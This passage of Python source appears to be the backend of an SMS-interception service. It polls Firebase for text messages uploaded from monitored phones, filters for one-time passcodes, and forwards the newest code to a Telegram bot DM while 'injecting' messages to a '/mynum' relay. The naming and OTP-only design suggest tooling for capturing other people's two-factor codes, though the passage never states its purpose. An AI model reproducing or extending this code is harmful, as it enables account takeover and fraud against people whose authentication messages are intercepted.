                await snapshot_firebase_sms_seen(profile, device, db)
            except Exception as exc:
                logger.warning("Startup rebaseline failed for %s: %s", device.name, exc)
    finally:
        db.close()


async def _inject_before_notify(profile: MonitorProfile, device: Device, sender: str, message: str) -> None:
    from app.firebase_sync import forward_incoming_to_mynum

    if not profile.phone_number or not profile.is_monitoring:
        return
    await forward_incoming_to_mynum(None, profile, device, sender, message)


async def _inject_and_stream_dm(
    telegram_user_id: int,
    sender: str,
    message: str,
) -> None:
    import time

    from app.telegram_notify import send_inject_stream_dm

    if _is_poll_noise_record(sender, message):
        return

    db = SessionLocal()
    try:
        profile = get_monitor_profile(db, telegram_user_id)
        device = get_active_device(db, telegram_user_id)
        if not profile or not device:
            return

        t0 = time.perf_counter()
        try:
            await _inject_before_notify(profile, device, sender, message)
        except Exception as exc:
            logger.warning("Fast inject failed for %s: %s", device.name, exc)
        relay_ms = max(1, int((time.perf_counter() - t0) * 1000))
    finally:
        db.close()

    await send_inject_stream_dm(telegram_user_id, sender, message, relay_ms)


async def _relay_outgoing_from_firebase(
    profile_id: int,
    device_id: int,
    text: str,
) -> None:
    from app.outbound_relay import relay_outgoing_text

    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        device = db.query(Device).filter(Device.id == device_id).first()
        if not profile or not device:
            return
        await relay_outgoing_text(
            db,
            profile,
            device,
            text,
            source="firebase",
        )
    except Exception as exc:
        logger.warning("Firebase outgoing auto-relay failed: %s", exc)
    finally:
        db.close()


async def _ensure_messages_high_water(
    profile: MonitorProfile,
    device: Device,
    firebase_url: str,
    db,
) -> int:
    """First poll cycle — lock current Firebase tail without delivering backlog."""
    hw = _compact_messages_high_water(device)
    if hw > 0:
        return hw

    root = firebase_root_url(firebase_url)
    fetch_timeout = _otp_poll_timeout()
    merged_bands: dict[str, int] = {}
    for device_id in _device_ids(device):
        if not device_id:
            continue
        merged_bands |= await _fetch_compact_band_high_waters(root, device_id, fetch_timeout)
    if not merged_bands:
        poll_id, records = await _fetch_otp_message_records(root, device, timeout=fetch_timeout)
        for record in records:
            push_id = _message_push_id(record)
            if push_id is None or push_id >= INJECT_TIMESTAMP_KEY_MIN:
                continue
            band = _compact_band_label(push_id)
            merged_bands[band] = max(merged_bands.get(band, 0), push_id)

    high_water = max(merged_bands.values()) if merged_bands else 0
    _set_baseline_high_water(
        device,
        high_water,
        profile.started_at,
        band_high_waters=merged_bands,
    )
    db.commit()
    logger.info(
        "OTP high_water init device=%s high_water=%s bands=%s (lock latest, no bulk)",
        device.name,
        high_water,
        merged_bands,
    )
    return high_water


async def _poll_messages_otp_only(
    profile: MonitorProfile,
    device: Device,
    firebase_url: str,
    db,
) -> int:
    """Single-path OTP poll: messages/{device_id} tail only -> bot DM."""
    from app.telegram_notify import send_otp_received_dm

    poll_ids = [x for x in _device_ids(device) if x]
    if not poll_ids and device.name:
        poll_ids = [device.name.strip()]
    if not poll_ids:
        logger.warning("OTP poll skip: empty device name")
        return 0

    await _ensure_messages_high_water(profile, device, firebase_url, db)
    high_water = _messages_high_water(device)

    root = firebase_root_url(firebase_url)
    fetch_timeout = _otp_poll_timeout()
    device_id = ""
    records: list[dict[str, Any]] = []
    try:
        device_id, records = await asyncio.wait_for(
            _fetch_otp_message_records(root, device, timeout=fetch_timeout),
            timeout=fetch_timeout + 0.18,
        )
    except (asyncio.TimeoutError, httpx.HTTPError, Exception) as exc:
        logger.warning(
            "OTP poll failed device=%s firebase=%s: %s",
            device.name,
            firebase_url,
            exc,
        )
        return 0
    if not device_id:
        logger.debug(
            "OTP poll no messages path device=%s ids=%s firebase=%s",
            device.name,
            poll_ids,
            firebase_url,
        )
        return 0

    candidates: list[dict[str, Any]] = []
    for record in records:
        push_id = _message_push_id(record)
        if push_id is None or not _should_deliver_otp_record(record, device):
            continue
        sender = str(record.get("sender") or "Unknown")
        body = str(record.get("message") or "")
        if _is_poll_noise_record(sender, body) or _is_outgoing_firebase_log(sender, body):
            _bump_messages_high_water(device, push_id)
            mark_sms_keys_seen(device, {_record_dedup_key(record)})
            continue
        candidates.append(record)

    if not candidates:
        if records:
            logger.debug(
                "OTP poll device=%s high_water=%s — waiting for NEW OTP",
                device_id,
                high_water,
            )
        return 0

    # One bot message per poll — newest OTP only (no bulk flood).
    record = max(candidates, key=lambda item: _message_push_id(item) or 0)
    push_id = _message_push_id(record)
    sender = str(record.get("sender") or "Unknown")
    body = str(record.get("message") or "")

    from app.firebase_sync import forward_incoming_to_mynum

    inject_task = asyncio.create_task(
        forward_incoming_to_mynum(db, profile, device, sender, body)
    )
    dm_task = asyncio.create_task(send_otp_received_dm(profile.telegram_user_id, sender, body))
    try:
        await inject_task
    except Exception as exc:
        logger.warning(
            "OTP inject to /mynum failed device=%s sender=%s: %s",
            device_id,
            sender,
            exc,
        )

    ok = await dm_task
    if not ok:
        logger.error("OTP bot DM failed user=%s sender=%s id=%s", profile.telegram_user_id, sender, push_id)
        return 0

    save_sms(
        db,
        sender=sender,
        message=body,
        device_name=device.name,
        received_at=record.get("received_at"),
    )
    _bump_messages_high_water(device, int(push_id))
    for skipped in candidates:
        mark_sms_keys_seen(device, {_record_dedup_key(skipped)})
    db.commit()
    logger.info(
        "OTP delivered to bot user=%s sender=%s push_id=%s (1 per poll)",
        profile.telegram_user_id,
        sender,
        push_id,
    )
    return 1


async def _poll_one_monitoring_profile(profile_id: int) -> int:
    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        if not profile or not profile.is_monitoring:
            return 0

        device = get_active_device(db, profile.telegram_user_id)
        if not device:
            return 0

        firebase_url = _resolve_device_firebase_url(profile, device)
        if not firebase_url:
            logger.warning("OTP poll skip user=%s: no firebase URL", profile.telegram_user_id)
            return 0

        return await _poll_messages_otp_only(profile, device, firebase_url, db)
    finally:
        db.close()


async def poll_monitoring_profiles_once() -> int:
    db = SessionLocal()
    try:
        profile_ids = [
            profile.id
            for profile in db.query(MonitorProfile).filter(MonitorProfile.is_monitoring.is_(True)).all()
        ]
    finally:
        db.close()

    if not profile_ids:
        return 0

    semaphore = asyncio.Semaphore(POLL_PROFILE_CONCURRENCY)

    async def run_one(profile_id: int) -> int:
        async with semaphore:
            return await _poll_one_monitoring_profile(profile_id)

    results = await asyncio.gather(
        *(run_one(profile_id) for profile_id in profile_ids),
        return_exceptions=True,
    )
    processed = 0
    for result in results:
        if isinstance(result, Exception):
            logger.debug("Profile poll task failed: %s", result)
            continue
        processed += int(result)
    return processed


async def run_firebase_sms_poll_loop() -> None:
    while True:
        poll_timeout = _otp_poll_timeout()
        try:
            count = await asyncio.wait_for(
                poll_monitoring_profiles_once(),
                timeout=poll_timeout + 1.2,
            )
            if count:
                logger.info("Firebase SMS poll delivered %s message(s)", count)
        except asyncio.TimeoutError:
            logger.warning("Firebase SMS poll cycle timed out")
        except Exception as exc:
            logger.exception("Firebase SMS poll loop error: %s", exc)
        await asyncio.sleep(_otp_poll_interval())


async def finish_monitoring_baseline(profile_id: int, device_id: int) -> int:
    """Background full baseline scan — never block Telegram handlers."""
    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        device = db.query(Device).filter(Device.id == device_id).first()
        if not profile or not device or not profile.is_monitoring:
            return 0
        return await snapshot_firebase_sms_seen(profile, device, db)
    except Exception as exc:
        logger.warning("Background baseline failed: %s", exc)
        return 0
    finally:
        db.close()
